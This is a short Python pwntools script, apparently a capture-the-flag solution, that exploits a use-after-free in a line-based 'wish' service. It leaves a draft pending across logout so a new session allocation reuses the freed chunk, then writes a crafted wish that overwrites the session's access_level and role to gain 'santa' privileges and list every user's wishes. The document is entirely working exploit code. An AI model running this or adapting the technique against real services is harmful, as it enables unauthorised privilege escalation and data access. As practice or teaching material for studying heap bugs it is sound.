#!/usr/bin/env python3
"""UAF: overwrite the session role/access_level and list every wish."""

import os
import sys

from pwn import context, remote

context.log_level = "error"

host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = int(sys.argv[2]) if len(sys.argv) > 2 else 1337

io = remote(host, port)
io.recvuntil(b"\n> ")


def cmd(data):
    io.sendline(data.encode() if isinstance(data, str) else data)
    return io.recvuntil(b"\n> ")[:-3]


user = "u" + os.urandom(4).hex()
cmd(f"REGISTER {user} p user")
cmd(f"LOGIN {user} p")

# 40-byte draft (0x50 chunk), left pending across LOGOUT.
cmd(b"WISH 1 " + b"A" * 40)
cmd("LOGOUT")
# Session allocation reuses the freed draft chunk; stale drafts[0] aliases it.
cmd(f"LOGIN {user} p")
cmd("DELETE 1")

# Importance 10 -> access_level; 40 filler bytes then 0x01 -> role = santa.
cmd(b"WISH 10 " + b"A" * 40 + b"\x01")

print(cmd("LIST").decode(errors="replace"))
io.close()
